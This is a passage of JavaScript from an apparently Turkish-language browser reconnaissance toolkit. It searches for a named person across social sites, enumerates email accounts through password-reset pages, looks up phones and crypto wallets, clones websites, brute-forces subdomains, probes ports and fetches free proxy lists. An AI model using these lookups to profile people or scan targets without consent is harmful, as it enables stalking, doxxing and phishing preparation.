      div.innerHTML = `<a href="${mapsUrl}" target="_blank" style="color:#4ade80;margin-right:12px;">[Google Maps]</a><a href="${osmUrl}" target="_blank" style="color:#60a5fa;">[OpenStreetMap]</a>`;
      $('svcOutput').appendChild(div);
    });
    const first = data[0];
    log('info', 'Yakındaki yerler (Overpass)...');
    const q = `[out:json];(node(around:200,${first.lat},${first.lon});way(around:200,${first.lat},${first.lon}););out center 15;`;
    const ov = await fetchTimeout('https://overpass-api.de/api/interpreter?data=' + encodeURIComponent(q), {}, 10000);
    const ovd = await ov.json();
    (ovd.elements || []).slice(0, 10).forEach(e => {
      const name = e.tags?.name || e.tags?.amenity || e.tags?.shop || 'isimsiz';
      log('', `  • ${name} (${e.tags?.amenity || e.tags?.shop || e.tags?.highway || '-'})`);
    });
  } catch (e) {
    log('err', 'Hata: ' + e.message);
  }
}

/* ============================================================
   İSİM OSINT
   ============================================================ */
async function svcNameOSINT(fullName) {
  log('info', `> "${fullName}" için kişi araması...`);
  const queries = [
    `"${fullName}" site:linkedin.com`,
    `"${fullName}" site:twitter.com`,
    `"${fullName}" site:instagram.com`,
    `"${fullName}" site:facebook.com`,
    `"${fullName}" email OR contact OR phone`,
    `"${fullName}" filetype:pdf`,
    `"${fullName}" site:github.com`
  ];
  log('dim', `${queries.length} sorgu DuckDuckGo HTML üzerinden...`);
  for (const q of queries) {
    try {
      const res = await fetchTimeout(
        'https://html.duckduckgo.com/html/?q=' + encodeURIComponent(q),
        { headers: { 'User-Agent': 'Mozilla/5.0' } },
        8000
      );
      const html = await res.text();
      const links = [...html.matchAll(/result__a[^>]*href="([^"]+)"[^>]*>([^<]+)</g)].slice(0, 3);
      if (links.length) {
        log('ok', `Sorgu: ${q}`);
        links.forEach(m => log('', `  ${m[2].replace(/<[^>]+>/g, '')} → ${m[1]}`));
      }
      await sleep(500);
    } catch {}
  }
  log('info', 'Not: Sonuçlar DuckDuckGo HTML üzerinden gelir, doğrulama gerekir.');
}

/* ============================================================
   TELEFON OSINT
   ============================================================ */
async function svcPhoneOSINT(phone) {
  const clean = phone.replace(/[^\d+]/g, '');
  log('info', `> ${clean} numarası analiz ediliyor...`);
  if (clean.startsWith('+90')) log('ok', 'Türkiye numarası (+90)');
  else if (clean.startsWith('+1')) log('ok', 'ABD/Kanada (+1)');
  else if (clean.startsWith('+44')) log('ok', 'Birleşik Krallık (+44)');
  else if (clean.startsWith('+49')) log('ok', 'Almanya (+49)');
  else log('dim', 'Ülke kodu tanınmadı');
  log('', `Uzunluk: ${clean.length} hane`);
  log('', `Temiz: ${clean}`);
  const links = [
    ['Google', `https://www.google.com/search?q=${encodeURIComponent(clean)}`],
    ['Truecaller', `https://www.truecaller.com/search/tr/${encodeURIComponent(clean)}`],
    ['NumLookup', `https://www.numlookup.com/${encodeURIComponent(clean)}`]
  ];
  links.forEach(([n, u]) => {
    const div = document.createElement('div');
    div.innerHTML = `<a href="${u}" target="_blank" style="color:#60a5fa;">[${n}]</a>`;
    $('svcOutput').appendChild(div);
  });
}

/* ============================================================
   KRİPTO OSINT
   ============================================================ */
async function svcCryptoOSINT(address) {
  log('info', `> ${address} cüzdanı sorgulanıyor...`);
  try {
    const res = await fetchTimeout(`https://blockchain.info/rawaddr/${encodeURIComponent(address)}?limit=5`, {}, 8000);
    if (res.ok) {
      const d = await res.json();
      log('ok', `Bitcoin cüzdanı bulundu`);
      log('', `Toplam alınan: ${(d.total_received / 1e8).toFixed(8)} BTC`);
      log('', `Toplam gönderilen: ${(d.total_sent / 1e8).toFixed(8)} BTC`);
      log('', `Bakiye: ${(d.final_balance / 1e8).toFixed(8)} BTC`);
      log('', `İşlem sayısı: ${d.n_tx}`);
      return;
    }
  } catch {}
  try {
    const res = await fetchTimeout(`https://api.ethplorer.io/getAddressInfo/${encodeURIComponent(address)}?apiKey=freekey`, {}, 8000);
    if (res.ok) {
      const d = await res.json();
      if (d.address) {
        log('ok', 'Ethereum cüzdanı bulundu');
        log('', `ETH bakiye: ${d.ETH?.balance || 0}`);
        log('', `İşlem sayısı: ${d.countTxs || 0}`);
        return;
      }
    }
  } catch {}
  log('warn', 'Cüzdan bulunamadı veya format tanınmadı.');
}

/* ============================================================
   3D OLUŞTURUCU
   ============================================================ */
async function svc3DGenerator(prompt) {
  log('info', `> "${prompt}" için 3D model...`);
  log('dim', 'three.ws/forge tarayıcıda açılıyor — API key gerekmez.');
  const url = 'https://three.ws/forge';
  const div = document.createElement('div');
  div.innerHTML = `<a href="${url}" target="_blank" style="color:#4ade80;font-size:14px;">[three.ws/forge aç]</a> — promptu yapıştır: <code style="color:#ffb3b8;">${esc(prompt)}</code>`;
  $('svcOutput').appendChild(div);
  log('info', 'Forge: ücretsiz hesap ile GLB indirilebilir.');
}

/* ============================================================
   RESİM OLUŞTURUCU (canvas, API'siz)
   ============================================================ */
function svcImageGenerator(prompt) {
  log('info', `> "${prompt}" için resim çiziliyor...`);
  const canvas = document.createElement('canvas');
  canvas.width = 512;
  canvas.height = 512;
  const ctx = canvas.getContext('2d');

  const p = prompt.toLowerCase();
  let bg = '#1a1a2e';
  if (p.includes('gece') || p.includes('night')) bg = '#0a0a1a';
  else if (p.includes('gün') || p.includes('day') || p.includes('güneş')) bg = '#87CEEB';
  else if (p.includes('deniz') || p.includes('sea') || p.includes('ocean')) bg = '#1e3a5f';
  else if (p.includes('orman') || p.includes('forest')) bg = '#1a3a1a';
  else if (p.includes('çöl') || p.includes('desert')) bg = '#e8c170';

  const grad = ctx.createLinearGradient(0, 0, 0, 512);
  grad.addColorStop(0, bg);
  grad.addColorStop(1, '#000');
  ctx.fillStyle = grad;
  ctx.fillRect(0, 0, 512, 512);

  if (p.includes('gece') || p.includes('night') || p.includes('yıldız')) {
    ctx.fillStyle = '#fff';
    for (let i = 0; i < 80; i++) {
      ctx.beginPath();
      ctx.arc(Math.random() * 512, Math.random() * 300, Math.random() * 1.5, 0, Math.PI * 2);
      ctx.fill();
    }
  }

  if (p.includes('güneş') || p.includes('sun') || p.includes('day')) {
    ctx.fillStyle = '#FFD700';
    ctx.beginPath();
    ctx.arc(400, 100, 40, 0, Math.PI * 2);
    ctx.fill();
  }

  if (p.includes('dağ') || p.includes('mountain')) {
    ctx.fillStyle = '#2d1b4e';
    ctx.beginPath();
    ctx.moveTo(0, 400);
    ctx.lineTo(150, 200);
    ctx.lineTo(300, 350);
    ctx.lineTo(450, 180);
    ctx.lineTo(512, 300);
    ctx.lineTo(512, 512);
    ctx.lineTo(0, 512);
    ctx.closePath();
    ctx.fill();
  }

  if (p.includes('araba') || p.includes('car') || p.includes('vehicle')) {
    ctx.fillStyle = '#E30A17';
    ctx.fillRect(150, 350, 200, 60);
    ctx.fillStyle = '#333';
    ctx.beginPath();
    ctx.arc(200, 410, 25, 0, Math.PI * 2);
    ctx.fill();
    ctx.beginPath();
    ctx.arc(300, 410, 25, 0, Math.PI * 2);
    ctx.fill();
    ctx.fillStyle = '#111';
    ctx.fillRect(180, 310, 140, 45);
    ctx.fillStyle = '#60a5fa';
    ctx.fillRect(190, 320, 50, 25);
    ctx.fillRect(250, 320, 50, 25);
  }

  if (p.includes('ev') || p.includes('house') || p.includes('home')) {
    ctx.fillStyle = '#8B4513';
    ctx.fillRect(180, 330, 150, 120);
    ctx.fillStyle = '#E30A17';
    ctx.beginPath();
    ctx.moveTo(150, 330);
    ctx.lineTo(255, 250);
    ctx.lineTo(360, 330);
    ctx.closePath();
    ctx.fill();
    ctx.fillStyle = '#FFD700';
    ctx.fillRect(230, 370, 40, 50);
  }

  if (p.includes('ağaç') || p.includes('tree')) {
    ctx.fillStyle = '#4a2c0a';
    ctx.fillRect(250, 350, 20, 100);
    ctx.fillStyle = '#2d5a2d';
    ctx.beginPath();
    ctx.arc(260, 320, 60, 0, Math.PI * 2);
    ctx.fill();
  }

  if (p.includes('deniz') || p.includes('sea') || p.includes('ocean')) {
    ctx.fillStyle = '#1e5a8a';
    ctx.fillRect(0, 400, 512, 112);
    ctx.strokeStyle = '#4a9aca';
    ctx.lineWidth = 2;
    for (let i = 0; i < 5; i++) {
      ctx.beginPath();
      ctx.moveTo(0, 420 + i * 20);
      for (let x = 0; x < 512; x += 40) {
        ctx.lineTo(x, 420 + i * 20 + Math.sin(x / 40 + i) * 5);
      }
      ctx.stroke();
    }
  }

  ctx.fillStyle = 'rgba(0,0,0,0.6)';
  ctx.fillRect(0, 470, 512, 42);
  ctx.fillStyle = '#fff';
  ctx.font = '14px monospace';
  ctx.fillText(prompt.slice(0, 50), 10, 496);

  const wrap = $('svcOutput');
  const div = document.createElement('div');
  div.style.cssText = 'margin-top:12px;';
  div.appendChild(canvas);
  wrap.appendChild(div);

  const a = document.createElement('a');
  a.href = canvas.toDataURL('image/png');
  a.download = 'generated_' + Date.now() + '.png';
  a.textContent = '[PNG İndir]';
  a.style.cssText = 'color:#4ade80;text-decoration:underline;display:inline-block;margin-top:8px;';
  wrap.appendChild(a);

  log('ok', '✓ Resim oluşturuldu (prosedürel, API\'siz).');
  log('info', 'Not: Gerçek AI resim için Imagen/Meshy API key gerekir. Bu canvas tabanlı basit çizim.');
}

/* ============================================================
   IBAN DOĞRULAMA
   ============================================================ */
function svcIBAN(iban) {
  const clean = iban.replace(/\s+/g, '').toUpperCase();
  if (!/^[A-Z]{2}\d{2}[A-Z0-9]{1,30}$/.test(clean)) {
    return log('err', '✗ Geçersiz IBAN formatı. Örnek: TR330006100519786457841326');
  }
  log('info', `> ${clean} doğrulanıyor...`);
  const country = clean.slice(0, 2);
  const checkDigits = clean.slice(2, 4);
  const bban = clean.slice(4);

  const countries = {
    TR: { name: 'Türkiye', len: 26 }, DE: { name: 'Almanya', len: 22 },
    FR: { name: 'Fransa', len: 27 }, GB: { name: 'Birleşik Krallık', len: 22 },
    NL: { name: 'Hollanda', len: 18 }, ES: { name: 'İspanya', len: 24 },
    IT: { name: 'İtalya', len: 27 }, CH: { name: 'İsviçre', len: 21 },
    AT: { name: 'Avusturya', len: 20 }, BE: { name: 'Belçika', len: 16 },
    US: { name: 'ABD', len: 0 }, RU: { name: 'Rusya', len: 33 },
    UA: { name: 'Ukrayna', len: 29 }, PL: { name: 'Polonya', len: 28 }
  };
  const info = countries[country];
  if (info) {
    log('ok', `Ülke: ${info.name} (${country})`);
    if (info.len && clean.length !== info.len) {
      log('warn', `⚠ Uzunluk ${clean.length}, beklenen ${info.len}`);
    }
  } else {
    log('dim', `Ülke kodu: ${country} (tanınmadı)`);
  }
  log('', `Kontrol basamakları: ${checkDigits}`);
  log('', `BBAN: ${bban}`);
  if (country === 'TR' && clean.length === 26) {
    log('ok', `Banka kodu: ${clean.slice(4, 9)}`);
    log('ok', `Hesap no: ${clean.slice(9, 21)}`);
  }

  const rearranged = clean.slice(4) + clean.slice(0, 4);
  let numeric = '';
  for (const ch of rearranged) {
    if (/\d/.test(ch)) numeric += ch;
    else numeric += (ch.charCodeAt(0) - 55).toString();
  }
  let mod = 0;
  for (let i = 0; i < numeric.length; i += 7) {
    mod = parseInt(String(mod) + numeric.slice(i, i + 7), 10) % 97;
  }
  if (mod === 1) {
    log('ok', '✓ IBAN GEÇERLİ (MOD-97 = 1)');
  } else {
    log('err', `✗ IBAN GEÇERSİZ (MOD-97 = ${mod})`);
  }
}

/* ============================================================
   TELEGRAM KULLANICI ADI KONTROLÜ
   ============================================================ */
async function svcTelegramCheck(username) {
  const clean = username.replace(/^@/, '').replace(/^https?:\/\/t\.me\//, '').replace(/\/$/, '');
  log('info', `> @${clean} kontrol ediliyor...`);
  const url = `https://t.me/${encodeURIComponent(clean)}`;
  log('', `URL: ${url}`);
  try {
    const res = await fetchTimeout('https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(url), {}, 8000);
    const html = await res.text();
    if (html.includes('tgme_page_title') || html.includes('tgme_page_extra') || html.includes('tgme_header_title')) {
      log('ok', `✓ @${clean} MEVCUT`);
      const title = html.match(/tgme_page_title[^>]*>([^<]+)</);
      if (title) log('', `Başlık: ${title[1].trim()}`);
      const extra = html.match(/tgme_page_extra[^>]*>([^<]+)</);
      if (extra) log('', `Üye: ${extra[1].trim()}`);
    } else if (html.includes('tgme_page') && html.includes('preview')) {
      log('ok', `✓ @${clean} MEVCUT (preview)`);
    } else {
      log('warn', `@${clean} bulunamadı veya sayfa boş.`);
    }
  } catch (e) {
    log('err', 'Hata: ' + e.message);
  }
  const div = document.createElement('div');
  div.innerHTML = `<a href="${url}" target="_blank" style="color:#60a5fa;">[t.me/${clean} aç]</a>`;
  $('svcOutput').appendChild(div);
}

/* ============================================================
   SİTE KOPYALAMA
   ============================================================ */
async function svcSiteClone(url) {
  if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
  log('info', `> ${url} kaynak kodu çekiliyor...`);
  try {
    const res = await fetchTimeout('https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(url), {}, 15000);
    const html = await res.text();
    log('ok', `HTML boyutu: ${html.length} karakter`);

    const t = html.match(/<title[^>]*>([^<]+)<\/title>/i);
    if (t) log('', `Title: ${t[1].trim()}`);

    const cssLinks = [...html.matchAll(/<link[^>]*rel=["']stylesheet["'][^>]*href=["']([^"']+)["']/gi)];
    log('info', `CSS dosyaları: ${cssLinks.length}`);
    cssLinks.slice(0, 10).forEach((m, i) => log('', `  ${i + 1}. ${m[1]}`));

    const jsLinks = [...html.matchAll(/<script[^>]*src=["']([^"']+)["']/gi)];
    log('info', `JS dosyaları: ${jsLinks.length}`);
    jsLinks.slice(0, 10).forEach((m, i) => log('', `  ${i + 1}. ${m[1]}`));

    const inlineCss = [...html.matchAll(/<style[^>]*>([\s\S]*?)<\/style>/gi)];
    log('info', `Inline CSS blok: ${inlineCss.length}`);
    inlineCss.slice(0, 3).forEach((m, i) => log('dim', `  Blok ${i + 1}: ${m[1].length} karakter`));

    const blob = new Blob([html], { type: 'text/html' });
    const blobUrl = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = blobUrl;
    a.download = (url.replace(/^https?:\/\//, '').replace(/[^a-z0-9]/gi, '_').slice(0, 40)) + '.html';
    a.textContent = '[HTML İndir]';
    a.style.cssText = 'color:#4ade80;text-decoration:underline;display:inline-block;margin-top:8px;margin-right:12px;';
    $('svcOutput').appendChild(a);

    for (const m of cssLinks.slice(0, 5)) {
      let cssUrl = m[1];
      if (cssUrl.startsWith('//')) cssUrl = 'https:' + cssUrl;
      else if (cssUrl.startsWith('/')) cssUrl = new URL(url).origin + cssUrl;
      else if (!cssUrl.startsWith('http')) cssUrl = new URL(cssUrl, url).href;
      try {
        const r = await fetchTimeout('https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(cssUrl), {}, 8000);
        const css = await r.text();
        const b = new Blob([css], { type: 'text/css' });
        const u = URL.createObjectURL(b);
        const link = document.createElement('a');
        link.href = u;
        link.download = cssUrl.split('/').pop().split('?')[0] || 'style.css';
        link.textContent = `[CSS: ${link.download}]`;
        link.style.cssText = 'color:#60a5fa;text-decoration:underline;display:inline-block;margin-top:4px;margin-right:8px;';
        $('svcOutput').appendChild(link);
        await sleep(200);
      } catch {}
    }

    log('ok', '✓ Kaynak kod çekildi. İndirme linkleri yukarıda.');
    log('info', 'Not: Tam clone için tarayıcıda "Save Page As" kullan.');
  } catch (e) {
    log('err', 'Hata: ' + e.message);
  }
}

/* ============================================================
   HTTP DURUM KONTROLÜ
   ============================================================ */
function svcLogCheck(url) {
  if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
  log('info', `> ${url} için HTTP durum kontrolü...`);
  fetchTimeout(url, { method: 'HEAD' }, 8000).then(res => {
    log('ok', `HTTP ${res.status} ${res.statusText}`);
    log('', `Server: ${res.headers.get('server') || '-'}`);
    log('', `Content-Type: ${res.headers.get('content-type') || '-'}`);
    log('', `Content-Length: ${res.headers.get('content-length') || '-'}`);
  }).catch(e => log('err', e.message));
}

/* ============================================================
   EMAIL → HESAPLAR
   ============================================================ */
async function svcEmailAccounts(email) {
  log('info', `> ${email} için hesap taraması...`);
  const checks = [
    ['Instagram', `https://www.instagram.com/accounts/password/reset/?email=${encodeURIComponent(email)}`],
    ['Twitter', `https://twitter.com/account/begin_password_reset?account_identifier=${encodeURIComponent(email)}`],
    ['Facebook', `https://www.facebook.com/login/identify/?ctx=recover&email=${encodeURIComponent(email)}`],
    ['Spotify', `https://www.spotify.com/tr/password-reset/?email=${encodeURIComponent(email)}`]
  ];
  checks.forEach(([n, u]) => {
    const div = document.createElement('div');
    div.innerHTML = `<a href="${u}" target="_blank" style="color:#60a5fa;">[${n} sıfırlama sayfası]</a> — email kayıtlıysa "sıfırlama gönderildi" der.`;
    $('svcOutput').appendChild(div);
  });
  log('info', 'Not: Bu sayfalar email kayıtlıysa farklı yanıt verir. Doğrulama gerekir.');
}

/* ============================================================
   GRAVATAR
   ============================================================ */
async function svcGravatar(email) {
  const hash = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(email.trim().toLowerCase()))
    .then(b => Array.from(new Uint8Array(b)).map(x => x.toString(16).padStart(2, '0')).join(''));
  const url = `https://www.gravatar.com/avatar/${hash}?d=404&s=200`;
  log('info', `Gravatar hash: ${hash}`);
  try {
    const res = await fetchTimeout(url, { method: 'HEAD' }, 6000);
    if (res.ok) {
      log('ok', '✓ Gravatar profili var!');
      const img = document.createElement('img');
      img.src = url;
      img.style.cssText = 'max-width:150px;border-radius:50%;margin-top:8px;';
      $('svcOutput').appendChild(img);
    } else log('warn', 'Gravatar profili yok.');
  } catch { log('warn', 'Kontrol edilemedi.'); }
}

/* ============================================================
   IP ASN
   ============================================================ */
async function svcIPASN(ip) {
  try {
    const res = await fetchTimeout(`https://ipwho.is/${encodeURIComponent(ip)}`, {}, 8000);
    const d = await res.json();
    if (d.success) {
      log('ok', `IP: ${d.ip}`);
      log('', `ASN: ${d.connection?.asn || '-'}`);
      log('', `Org: ${d.connection?.org || '-'}`);
      log('', `ISP: ${d.connection?.isp || '-'}`);
      log('', `Ülke: ${d.country} / ${d.city}`);
    } else log('warn', d.message || 'Geçersiz IP');
  } catch (e) { log('err', e.message); }
}

/* ============================================================
   REVERSE DNS
   ============================================================ */
async function svcReverseDNS(ip) {
  try {
    const res = await fetchTimeout(`https://dns.google/resolve?name=${encodeURIComponent(ip)}&type=PTR`, {}, 8000);
    const d = await res.json();
    const ans = d.Answer || [];
    if (!ans.length) return log('warn', 'PTR kaydı yok.');
    ans.forEach(a => log('ok', `${ip} → ${a.data}`));
  } catch (e) { log('err', e.message); }
}

/* ============================================================
   TOR CHECK
   ============================================================ */
async function svcTorCheck(ip) {
  try {
    const res = await fetchTimeout(`https://check.torproject.org/torbulkexitlist`, {}, 10000);
    const text = await res.text();
    const list = text.split('\n').map(x => x.trim());
    if (list.includes(ip.trim())) log('ok', `✓ ${ip} Tor exit node!`);
    else log('dim', `${ip} Tor exit node değil.`);
  } catch (e) { log('err', e.message); }
}

/* ============================================================
   DISPOSABLE EMAIL
   ============================================================ */
async function svcDisposable(email) {
  const domain = email.split('@')[1]?.toLowerCase();
  if (!domain) return log('warn', 'Geçersiz email.');
  try {
    const res = await fetchTimeout('https://raw.githubusercontent.com/disposable-email-domains/disposable-email-domains/master/disposable_email_blocklist.conf', {}, 10000);
    const text = await res.text();
    const list = text.split('\n').map(x => x.trim().toLowerCase());
    if (list.includes(domain)) log('ok', `✓ ${domain} disposable (geçici) email domain!`);
    else log('dim', `${domain} disposable listede yok.`);
  } catch (e) { log('err', e.message); }
}

/* ============================================================
   ACCOUNT GUIDE
   ============================================================ */
async function svcAccountGuide(platform) {
  const guides = {
    instagram: 'Instagram → Ayarlar → Hesap → Hesabımı Sil → Kalıcı olarak sil. 30 gün geri alma süresi var.',
    telegram: 'Telegram → Ayarlar → Gizlilik ve Güvenlik → Hesabımı Sil. 5 dakika içinde onayla.',
    onlyfans: 'OnlyFans → Ayarlar → Hesap → Hesabı Sil. Önce abonelikleri iptal et. support@onlyfans.com üzerinden de talep edilebilir.',
    facebook: 'Facebook → Ayarlar → Hesabın → Devre Dışı Bırakma ve Silme → Sil.',
    twitter: 'Twitter → Ayarlar → Hesabın → Hesabını devre dışı bırak. 30 gün içinde geri alınabilir.'
  };
  const key = platform.toLowerCase().trim();
  log('info', guides[key] || 'Platform tanınmadı. instagram, telegram, onlyfans, facebook, twitter dene.');
}

/* ============================================================
   DNS + WHOIS
   ============================================================ */
async function svcDNS(domain) {
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  for (const type of ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA', 'CNAME']) {
    try {
      const res = await fetchTimeout(`https://dns.google/resolve?name=${encodeURIComponent(domain)}&type=${type}`, {}, 8000);
      const data = await res.json();
      const ans = data.Answer || [];
      log('ok', `═══ ${type} ═══`);
      if (!ans.length) log('dim', '  (kayıt yok)');
      else ans.forEach(a => log('', `  ${a.data} (TTL ${a.TTL})`));
      await sleep(100);
    } catch (e) { log('err', `${type}: ${e.message}`); }
  }
  try {
    const res = await fetchTimeout(`https://rdap.org/domain/${encodeURIComponent(domain)}`, {}, 10000);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const d = await res.json();
    log('info', '═══ WHOIS (RDAP) ═══');
    if (d.ldhName) log('ok', 'Domain: ' + d.ldhName);
    if (d.status) log('ok', 'Durum: ' + d.status.join(', '));
    (d.events || []).forEach(ev => log('', `${ev.eventAction}: ${ev.eventDate}`));
  } catch (e) { log('warn', 'RDAP alınamadı: ' + e.message); }
}

/* ============================================================
   GEOIP
   ============================================================ */
async function svcGeoIP(ip) {
  try {
    const res = await fetchTimeout(`https://ipwho.is/${encodeURIComponent(ip)}`, {}, 8000);
    const d = await res.json();
    if (!d.success) throw new Error(d.message || 'Geçersiz IP');
    log('ok', `IP: ${d.ip}`);
    log('', `Ülke: ${d.country} (${d.country_code})`);
    log('', `Bölge/Şehir: ${d.region} / ${d.city}`);
    log('', `Koordinat: ${d.latitude}, ${d.longitude}`);
    log('', `Zaman Dilimi: ${d.timezone?.id || '-'}`);
    log('', `ISP: ${d.connection?.isp || '-'}`);
    log('', `ASN: ${d.connection?.asn || '-'}`);
    if (d.latitude && d.longitude) {
      const a = document.createElement('a');
      a.href = `https://www.google.com/maps?q=${d.latitude},${d.longitude}`;
      a.target = '_blank';
      a.rel = 'noopener';
      a.textContent = "[Google Maps'te Aç]";
      a.style.cssText = 'color:#60a5fa;text-decoration:underline;display:inline-block;margin-top:6px';
      $('svcOutput').appendChild(a);
    }
  } catch (e) { log('err', 'Hata: ' + e.message); }
}

/* ============================================================
   SUBDOMAIN — RATE LIMIT FIX
   ============================================================ */
async function svcSubdomain(domain) {
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  const words = ['www','mail','ftp','admin','dev','test','stage','blog','forum','news','vpn','api','cdn','stats','portal','store','help','server','cloud','files','video','sso','login','auth','backup','db','sql','redis','elastic','kibana','grafana','prometheus','jenkins','gitlab','webmail','ns1','ns2','m','mobile','shop','app','dashboard','panel','cpanel','autodiscover','autoconfig'];
  log('info', `> ${domain} için ${words.length} subdomain taranıyor (rate-limit korumalı)...`);
  let found = 0;
  const queue = [...words];
  async function worker() {
    while (queue.length) {
      const w = queue.shift();
      const sub = `${w}.${domain}`;
      try {
        const res = await fetchTimeout(`https://dns.google/resolve?name=${encodeURIComponent(sub)}&type=A`, {}, 5000);
        const d = await res.json();
        const ips = (d.Answer || []).filter(a => a.type === 1).map(a => a.data);
        if (ips.length) { found++; log('ok', `✓ ${sub} → ${ips.join(', ')}`); }
      } catch {}
      await sleep(120);
    }
  }
  await Promise.all(Array.from({ length: 2 }, worker));
  log('ok', `Bulunan subdomain: ${found}`);
}

/* ============================================================
   PORT SCAN
   ============================================================ */
async function svcPortScan(host) {
  host = host.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  log('info', `> ${host} HTTP/HTTPS port kontrolü...`);
  const ports = [80, 443, 8080, 8443, 3000, 5000, 8000];
  for (const p of ports) {
    const proto = (p === 443 || p === 8443) ? 'https' : 'http';
    const target = `${proto}://${host}:${p}/`;
    try {
      const res = await fetchTimeout('https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(target), {}, 4000);
      if (res.ok) log('ok', `✓ ${p}/${proto.toUpperCase()} erişilebilir`);
      else log('dim', `✗ ${p} yanıt yok`);
    } catch { log('dim', `✗ ${p} zaman aşımı`); }
    await sleep(150);
  }
}

/* ============================================================
   BREACH
   ============================================================ */
async function svcBreach(email) {
  let key = prompt('HaveIBeenPwned API Key (varsa gir, yoksa boş bırak):', localStorage.getItem('hst_hibp_key') || '');
  if (key === null) return;
  key = key.trim();
  if (key) localStorage.setItem('hst_hibp_key', key);
  if (!key) { log('warn', 'API key olmadan HIBP v3 sorgulanamaz.'); return; }
  try {
    const res = await fetchTimeout(`https://haveibeenpwned.com/api/v3/breachedaccount/${encodeURIComponent(email)}?truncateResponse=false`, {
      headers: { 'hibp-api-key': key, 'user-agent': 'HapsolmusumTool' }
    }, 10000);
    if (res.status === 404) return log('ok', "✓ Hiçbir breach'te görünmüyor.");
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const arr = await res.json();
    arr.forEach(b => log('warn', `⚠ ${b.Name} (${b.BreachDate}) — ${b.Domain}`));
  } catch (e) { log('err', 'HIBP Hatası: ' + e.message); }
}

/* ============================================================
   SSL
   ============================================================ */
async function svcSSL(domain) {
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  try {
    const text = await relayGet(`https://crt.sh/?q=${encodeURIComponent(domain)}&output=json`, 12000);
    const arr = JSON.parse(text);
    const unique = [...new Map(arr.map(c => [c.serial_number, c])).values()];
    log('ok', `Toplam ${unique.length} sertifika`);
    unique.slice(0, 15).forEach((c, i) => {
      log('', `${i + 1}. ${c.name_value}`);
      log('dim', `   Issuer: ${c.issuer_name}`);
      log('dim', `   Geçerlilik: ${c.not_before} → ${c.not_after}`);
    });
  } catch (e) { log('err', 'Hata: ' + e.message); }
}

/* ============================================================
   WAYBACK
   ============================================================ */
async function svcWayback(domain) {
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  try {
    const res = await fetchTimeout(`https://archive.org/wayback/available?url=${encodeURIComponent(domain)}`, {}, 8000);
    const d = await res.json();
    const snap = d.archived_snapshots?.closest;
    if (snap) {
      log('ok', 'Bulundu!');
      log('', `URL: ${snap.url}`);
      log('', `Tarih: ${snap.timestamp}`);
    } else log('warn', 'Arşiv kaydı bulunamadı.');
    log('info', `Tümü: https://web.archive.org/web/*/${domain}`);
  } catch (e) { log('err', 'Hata: ' + e.message); }
}

/* ============================================================
   URL ANALYZER
   ============================================================ */
async function svcURLAnalyze(url) {
  if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
  try {
    const html = await relayGet(url, 12000);
    log('ok', `Boyut: ${html.length} karakter`);
    const t = html.match(/<title[^>]*>([^<]+)<\/title>/i);
    if (t) log('', 'Title: ' + t[1].trim());
    const desc = html.match(/<meta[^>]*name=["']description["'][^>]*content=["']([^"']+)["']/i);
    if (desc) log('', 'Description: ' + desc[1].trim());
    log('', 'Linkler: ' + (html.match(/<a\s[^>]*href=/gi) || []).length);
    log('', 'Resimler: ' + (html.match(/<img\s/gi) || []).length);
    log('', 'Scriptler: ' + (html.match(/<script\s/gi) || []).length);
  } catch (e) { log('err', 'Hata: ' + e.message); }
}

/* ============================================================
   CVE
   ============================================================ */
async function svcCVE(q) {
  try {
    const res = await fetchTimeout(`https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=${encodeURIComponent(q)}&resultsPerPage=8`, {}, 12000);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const d = await res.json();
    const vulns = d.vulnerabilities || [];
    if (!vulns.length) return log('warn', 'Sonuç bulunamadı.');
    log('ok', `Toplam ${d.totalResults}, ilk ${vulns.length}:`);
    vulns.forEach(v => {
      const c = v.cve;
      const desc = c.descriptions?.find(x => x.lang === 'en')?.value || '';
      log('ok', c.id);
      log('', '   ' + desc.slice(0, 220));
    });
  } catch (e) { log('err', 'Hata: ' + e.message); }
}

/* ============================================================
   SECURITY HEADERS
   ============================================================ */
async function svcSecurity(url) {
  if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
  try {
    const html = await relayGet(url, 10000);
    log('', 'HTTPS referansı: ' + /https:\/\//i.test(html));
    log('', 'Form var: ' + /<form/i.test(html));
    log('', 'Script var: ' + /<script/i.test(html));
    log('', 'iframe var: ' + /<iframe/i.test(html));
  } catch (e) { log('err', 'Hata: ' + e.message); }
}

async function relayGet(url, timeout = 6000) {
  const relays = [
    'https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(url),
    'https://api.allorigins.win/raw?url=' + encodeURIComponent(url)
  ];
  for (const r of relays) {
    try {
      const res = await fetchTimeout(r, {}, timeout);
      if (res.ok) return await res.text();
    } catch {}
  }
  throw new Error('CORS relay başarısız');
}

/* ============================================================
   PROXY
   ============================================================ */
async function svcProxyFetch() {
  log('info', '> GitHub kaynaklarından proxy çekiliyor...');
  const sources = [
    'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt',
    'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt',
    'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt',
    'https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/http.txt'
  ];
  const all = [];
  const results = await Promise.allSettled(sources.map(async (u, i) => {
    const res = await fetchTimeout(u, {}, 12000);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const text = await res.text();
    const lines = text.split('\n').map(x => x.trim()).filter(x => x && !x.startsWith('#') && /^[^:\s]+:\d{2,5}$/.test(x));
    return { i, lines };
  }));
